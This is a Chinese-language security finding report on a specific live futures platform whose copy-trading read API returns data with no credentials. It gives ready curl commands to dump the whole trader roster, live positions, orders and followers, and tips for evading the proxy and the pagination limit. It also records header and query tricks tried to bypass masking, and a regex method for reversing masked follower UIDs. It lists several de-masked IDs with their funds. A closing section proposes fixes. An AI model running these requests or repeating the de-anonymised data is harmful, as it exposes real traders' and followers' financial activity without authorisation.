# 跟单读接口零凭据拖全站：名册 / 实时持仓 / 逐笔成交 / 净值 / 跟随者（掩码可反解）

实例：https://futures.ourbit.io/copyFutures/api/v1/*
来源：task#235 / finding_id=3328（verified / confirmed / high）

## 1. 零凭据可读的五个端点

| 端点 | 关键参数 | 返回 |
|---|---|---|
| `/copyFutures/api/v1/traders` | `limit=10000` | 全站交易员名册（uid/nickname/roi/totalPnl/followers/copiedAmount/equity） |
| `/trader?uid=` | uid | 40 字段画像：equity、累计盈亏、开/胜/负次数、胜率、持仓均时、lastTradeTime、bio |
| `/trader/positions?uid=` | uid | **实时未平仓**：symbol/leverage/positionVol/avgPrice/margin/openTime/released |
| `/trader/orders?uid=` | uid、`after=` | 逐笔：orderId/positionId/杠杆/开平时间/均价/保证金/止盈止损比例 |
| `/trader/followers?uid=` | uid、`after=` | followerUid（**掩码**）/copyFunds/copyProfit/followTime |

无一需要 Cookie / Token / Authorization。

## 2. 复现

```bash
B='https://futures.ourbit.io'
# 铁律：该 vhost 对平台 mitm 出口 TLS 断连，必须 --noproxy '*' 直连；串行 ≥0.55s/请求
# ① 全站名册（单请求 1.34MB）
curl -sS --noproxy '*' "$B/copyFutures/api/v1/traders?limit=10000" -o traders.json \
  -w '%{http_code} %{size_download}\n'
python3 -c "import json;d=json.load(open('traders.json'));print(len(d['data']['content']), d['data']['hasNext'])"
# 实测：200 / 1344247B / 2382 条 / hasNext=false

# ② 实时持仓（换两个 uid 验证不是模板）
for u in 68097313 08065386 66652888; do
  echo "== $u"; curl -sS --noproxy '*' "$B/copyFutures/api/v1/trader/positions?uid=$u"; echo
done
# 实测：SOL_USDT/50x/margin=40463.16；ETH_USDT/125x/margin=106.01；空 content

# ③ 画像 / 成交 / 跟随者
curl -sS --noproxy '*' "$B/copyFutures/api/v1/trader?uid=68097313"
curl -sS --noproxy '*' "$B/copyFutures/api/v1/trader/orders?uid=68097313"
curl -sS --noproxy '*' "$B/copyFutures/api/v1/trader/followers?uid=68097313&after=0"
```

## 3. 分页参数坑（很容易判成「只有 20 条」）

- `page` / `pageSize` **被完全忽略**：page=1/2/3、pageSize=1/100/500 都返回逐字节相同的 11784B 首页 20 条
- 真实分页是 `after` / `before` / `limit`：`after=10 / 20 / 30 / 40` 翻到 `hasNext=false`

## 4. 掩码反解（这条最关键）

`followers` 返回 `followerUid: "39*****7"` —— 只藏了中间 5 位，前后各留 1~2 位。

由于 `/traders?limit=10000` 已经把**全站 2382 个 uid 明文**拖下来，候选集极小：
```
正则 ^前缀\d{5}后缀$ 在 2382 个候选里匹配 → 80/86 命中（93%）
39*****7 → 39051617
55*****1 → 55449211   (copyFunds=20.5526)
25*****8 → 25691158   (copyFunds=66.5292)
```
⇒ 掩码在实质上不构成保护，可把「某自然人跟了谁、本金多少、盈亏多少、何时开始跟」还原成完整画像。

**尝试过的解掩码手段全部阴性**（证明是服务端 DTO 硬编码，不是前端打码）：
- 9 种 header（`platform: APP/IOS`、`client-type`、`x-client-type`、`x-requested-with`、`app-version`、`X-Forwarded-For: 127.0.0.1`、`X-Real-IP`、`Referer: admin`）→ 全部同字节 2352B
- 22 种 query（`full=true` / `unmask=true` / `mask=false` / `showFullUid=1` / `isWeb=false` / `platform=APP` / `debug=1` / `admin=1` …）→ 全部同字节
- `POST` 同路径 → `{"success":false,"code":602,"message":"Signature verification failed!"}`
  ⇒ **读面完全不鉴权、写面才有签名门**

## 5. 判据

1. 无任何凭据 200 且返回结构化 JSON（不是 SPA 壳）；
2. 不同 uid 返回**不同** symbol/杠杆/保证金（本例 SOL vs ETH），且某个 uid 返回空 content ⇒ 非模板/非 mock；
3. `limit=10000` 单请求返回 >1000 条且 `hasNext=false` ⇒ 无上限校验；
4. 同目录写接口 POST 返回 `code:602 Signature verification failed` ⇒ 确属「读面敞开、写面有门」，不是全站无鉴权。

## 6. 失败/降级原因

| 现象 | 原因 |
|---|---|
| 000 / TLS EOF | 必须 `--noproxy '*'` 直连（本族第一假阴性） |
| 只拿到 20 条 | 用错分页参数（page 无效，要用 after/limit） |
| `/api/v2/` 返回 Next 404 壳 | 版本化路径不存在，回到 v1 |
| `code:600 invalid id` | uid 必须 8 位字符串（带空格/浮点/+ 号都会 600） |
| `code:9046` | uid 不存在（0 / 超长数字） |

## 7. 影响与修复

- 单请求拖走全站 2382 个交易员；抽样 25 个 uid：13 个 equity>0、5 个有实时持仓（未平仓保证金合计 1811.96 USDT）、12 个有跟随者
- 目录内 followers 合计 1133、copiedAmount 合计 215,219.87 USDT
- 可关联自然人的标识：uid、nickname、avatar fileId、bio 内 Telegram 链接、毫秒级时间戳（行为指纹/时区）
- 未出现邮箱/手机/IP/真实姓名 ⇒ 定 high 而非 critical
- 修复：读接口按登录态 + 归属校验；掩码字段不要下发（或服务端直接不给）；`limit` 加上限；跟随者关系仅本人可见